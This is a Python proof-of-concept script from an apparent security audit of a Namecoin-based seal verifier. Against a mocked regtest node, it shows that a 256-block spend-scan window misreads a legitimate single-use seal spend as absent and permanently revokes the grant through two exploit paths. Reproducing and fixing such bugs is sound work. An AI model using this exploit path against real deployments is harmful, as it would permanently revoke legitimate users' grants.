#!/usr/bin/env python3
"""
PoC for H-S2-08 (Class I, HIGH):
256-Block Cold Spend-Scan Window Misclassifies Legitimate `single_use_1_of_2` Consumption
(> 256 Blocks After Seal Creation) as `absent_from_utxo = True` -> Permanent Irreversible
`SEAL_SPENT` Closure in `FencedJournal` (Also Bypassing G7-05 Anti-DoS).

Empirically demonstrates against UNMODIFIED `tools/nc_rpc_adapter.py` + `tools/seallink_verifier.py`:
  1. Exploit Path A (`build_chain_view` at `tools/nc_rpc_adapter.py:1212-1224, 2245`):
     A `single_use_1_of_2` seal created at h=10 is legitimately consumed by the grantee via
     Branch-0 (`0x11`) at h=280 (270 > 256 blocks later). When `build_chain_view` runs without
     `use_txid` (optional in `ProofPathEntry`, or an attacker presenting a mismatched/unhinted
     invocation), `_find_spender_cold` scans blocks 10..265 with `require_spender_tx=False`,
     misses `T_use` at h=280, and emits `absent_from_utxo = True` -> `evaluate_single_use_seal`
     (L3128-3145) writes a PERMANENT `SEAL_SPENT` closure on `grant_id` into `FencedJournal`!
  2. Exploit Path B (`pre_effect_recheck` at `tools/nc_rpc_adapter.py:2761`):
     EVEN WHEN the honest grantee supplies `use_txid` (so initial `build_chain_view` succeeds
     and `evaluate_single_use_seal` returns `ready_once` — serving as our Negative Control!),
     calling `pre_effect_recheck(cv, seal_outpoints=[(seal_txid, 0)])` re-scans 10..265 with
     `require_spender_tx=False`, stamps `absent_from_utxo = True` right over the valid output,
     and causes `evaluate_single_use_seal` to permanently close `grant_id`!
"""
from __future__ import annotations

import json
from pathlib import Path
import sys
from typing import Any

from jsonschema import Draft202012Validator
from referencing import Registry, Resource
from referencing.jsonschema import DRAFT202012

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import nc_rpc_adapter as nca
import seallink_ref as sl
import seallink_verifier as sv


def _validate_chainview_schema(cv_raw: dict) -> list[str]:
    resources = []
    for sp in list((ROOT / "schemas").glob("*.schema.json")) + list((ROOT / "conformance" / "schemas").glob("*.schema.json")):
        doc = json.loads(sp.read_text(encoding="utf-8"))
        resources.append((doc["$id"], Resource.from_contents(doc, default_specification=DRAFT202012)))
    cv_doc = json.loads((ROOT / "conformance" / "schemas" / "chainview.schema.json").read_text(encoding="utf-8"))
    val = Draft202012Validator(cv_doc, registry=Registry().with_resources(resources))
    return [e.message for e in val.iter_errors(cv_raw)]


def main() -> None:
    assert sv.validate_against_schema("schemas/common.schema.json#/$defs/Hex64", "zz", require_jsonschema=True) == "WIRE_MEMBER"

    gen = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"
    sk_iss = sl.sha256(b"h-s2-08-iss")
    pk_iss = sl.compressed_pubkey(sk_iss)
    sk_gr = sl.sha256(b"h-s2-08-gr")
    pk_gr = sl.compressed_pubkey(sk_gr)
    sk_f = sl.sha256(b"h-s2-08-fund")
    pk_f = sl.compressed_pubkey(sk_f)
    spk_f, _ = sl.compile_script_policy({"kind": "key", "pk": pk_f})

    su_pol = {"kind": "branch", "template": "single_use_1_of_2", "keys": {"issuer": pk_iss, "grantee": pk_gr}}
    su_spk, su_ws = sl.compile_script_policy(su_pol)
    assert su_ws is not None

    fund_txid = sl.sha256(b"h-s2-08-fund-tx").hex()
    seal_txid = sl.sha256(b"h-s2-08-seal-tx").hex()
    use_txid = sl.sha256(b"h-s2-08-use-tx").hex()
    inv_caddr = sl.sha256(b"h-s2-08-inv-caddr").hex()
    gid = sl.sha256(b"h-s2-08-grant-id").hex()

    opret_11 = sl.encode_opreturn(0x11, inv_caddr)
    sig_all = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"

    tip_h = 285
    t0 = 1700000000
    bhash_by_h = {0: gen}
    for h in range(1, tip_h + 1):
        bhash_by_h[h] = sl.sha256(f"h-s2-08-blk-{h}".encode()).hex()
    h_by_bhash = {bh: h for h, bh in bhash_by_h.items()}

    tx_fund = {
        "txid": fund_txid,
        "version": 2,
        "blockhash": bhash_by_h[5],
        "confirmations": tip_h - 5 + 1,
        "vin": [],
        "vout": [{"n": 0, "value": 0.01, "value_sat": 1000000, "scriptPubKey": {"hex": spk_f.hex()}}],
    }
    tx_seal = {
        "txid": seal_txid,
        "version": 2,
        "blockhash": bhash_by_h[10],
        "confirmations": tip_h - 10 + 1,
        "vin": [{"txid": fund_txid, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig_all, pk_f]}],
        "vout": [{"n": 0, "value": 0.0001, "value_sat": 10000, "scriptPubKey": {"hex": su_spk.hex()}}],
    }
    # Legitimate grantee Branch-0 0x11 consumption confirmed at block 280 (270 > 256 blocks after seal creation at h=10!)
    tx_use = {
        "txid": use_txid,
        "version": 2,
        "blockhash": bhash_by_h[280],
        "confirmations": tip_h - 280 + 1,
        "vin": [{"txid": seal_txid, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [sig_all, "", su_ws.hex()]}],
        "vout": [
            {"n": 0, "value": 0, "value_sat": 0, "scriptPubKey": {"hex": opret_11.hex()}},
            {"n": 1, "value": 0.00005, "value_sat": 5000, "scriptPubKey": {"hex": spk_f.hex()}},
        ],
    }
    txs_by_id = {fund_txid: tx_fund, seal_txid: tx_seal, use_txid: tx_use}
    txs_by_h = {5: [tx_fund], 10: [tx_seal], 280: [tx_use]}

    def mock_rpc(method: str, *args: Any) -> Any:
        if method == "getblockchaininfo":
            return {
                "chain": "regtest",
                "blocks": tip_h,
                "headers": tip_h,
                "bestblockhash": bhash_by_h[tip_h],
                "initialblockdownload": False,
                "mediantime": t0 + tip_h * 600 - 300,
            }
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": tip_h}}
        if method == "getblockhash":
            return bhash_by_h[int(args[0])]
        if method == "getblockheader":
            bh = str(args[0])
            hh = h_by_bhash[bh]
            return {"hash": bh, "height": hh, "time": t0 + hh * 600, "mediantime": t0 + hh * 600 - 300, "confirmations": tip_h - hh + 1}
        if method == "getblock":
            bh = str(args[0])
            hh = h_by_bhash[bh]
            return {"hash": bh, "height": hh, "tx": txs_by_h.get(hh, [])}
        if method == "getrawmempool":
            return []
        if method == "gettxspendingprevout":
            return []
        if method == "getrawtransaction":
            tid = str(args[0])
            if tid in txs_by_id:
                return txs_by_id[tid]
            raise RuntimeError('error code: -5 No such mempool or blockchain transaction')
        if method == "gettxout":
            # (seal_txid, 0) was spent at block 280 -> absent from UTXO set!
            if str(args[0]) == seal_txid and int(args[1]) == 0:
                return None
            return {"confirmations": 5, "scriptPubKey": {"hex": spk_f.hex()}}
        raise RuntimeError(f"unexpected RPC {method}")

    obs = nca.ColdNamecoinObserver(
        mock_rpc,
        [("peer1", mock_rpc)],
        network="regtest",
        clock_mode="regtest_deterministic",
        allow_local_clock_for_testing=True,
    )
    seal_obj = {"txid": seal_txid, "vout": 0, "script_policy": su_pol}
    grant_stub = {"revocation": {"mode": "seal", "kind": "single_use", "seal": seal_obj}}
    v = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=gen, enforce_schemas=True, require_jsonschema=True)

    # =========================================================================
    # EXPLOIT PATH A: build_chain_view without use_txid (optional in ProofPathEntry
    # or attacker presenting unhinted/wrong use_txid) emits absent_from_utxo=True
    # -> permanent SEAL_SPENT closure in FencedJournal!
    # =========================================================================
    cv_unhinted = obs.build_chain_view(wire_objects=[grant_stub])
    assert not _validate_chainview_schema(cv_unhinted)
    assert cv_unhinted["node_reachable"] is True
    assert cv_unhinted["txs"][seal_txid]["outputs"]["0"].get("absent_from_utxo") is True, (
        "Expected ColdNamecoinObserver to misclassify >256-block single_use spend as absent_from_utxo=True"
    )

    j_a = sv.FencedJournal(sl.sha256(b"poc-h-s2-08-a").hex(), chain_scope=("regtest", gen))
    st_a, err_a, jw_a = v.evaluate_single_use_seal(seal_obj, None, inv_caddr, 1, sv.ChainView(cv_unhinted), journal=j_a, grant_id=gid)
    assert (st_a, err_a) == ("revoked", "SEAL_SPENT") and jw_a is not None
    # Grant is now PERMANENTLY CLOSED in FencedJournal!
    assert j_a.lookup_closure({"subject_id": gid, "subject_kind": "grant"}, cause="SEAL_SPENT") is not None

    # =========================================================================
    # NEGATIVE CONTROL + EXPLOIT PATH B:
    # With use_txid hinted, initial build_chain_view succeeds ("ready_once")!
    # THEN pre_effect_recheck(cv_ok, [(seal_txid, 0)]) overwrites absent_from_utxo=True
    # and PERMANENTLY CLOSES the legitimate grant!
    # =========================================================================
    cv_hinted = obs.build_chain_view(wire_objects=[grant_stub, {"use_txid": use_txid}])
    assert not _validate_chainview_schema(cv_hinted)
    j_b = sv.FencedJournal(sl.sha256(b"poc-h-s2-08-b").hex(), chain_scope=("regtest", gen))
    st_ok, err_ok, jw_ok = v.evaluate_single_use_seal(seal_obj, use_txid, inv_caddr, 1, sv.ChainView(cv_hinted), journal=j_b, grant_id=gid)
    assert (st_ok, err_ok, jw_ok) == ("ready_once", None, None), f"Negative control failed: {(st_ok, err_ok, jw_ok)}"

    # Now run standard pre_effect_recheck on the active seal -> corrupts output with absent_from_utxo=True!
    cv_rechecked = obs.pre_effect_recheck(cv_hinted, seal_outpoints=[(seal_txid, 0)])
    assert not _validate_chainview_schema(cv_rechecked)
    assert cv_rechecked["txs"][seal_txid]["outputs"]["0"].get("absent_from_utxo") is True
    st_b, err_b, jw_b = v.evaluate_single_use_seal(seal_obj, use_txid, inv_caddr, 1, sv.ChainView(cv_rechecked), journal=j_b, grant_id=gid)
    assert (st_b, err_b) == ("revoked", "SEAL_SPENT") and jw_b is not None
    assert j_b.lookup_closure({"subject_id": gid, "subject_kind": "grant"}, cause="SEAL_SPENT") is not None

    print("PASS H-S2-08 (Class I, HIGH): Confirmed >256-block single_use_1_of_2 spend is misclassified absent_from_utxo=True by BOTH build_chain_view (unhinted) and pre_effect_recheck (even when hinted!), writing an irreversible SEAL_SPENT closure in FencedJournal.")


if __name__ == "__main__":
    main()
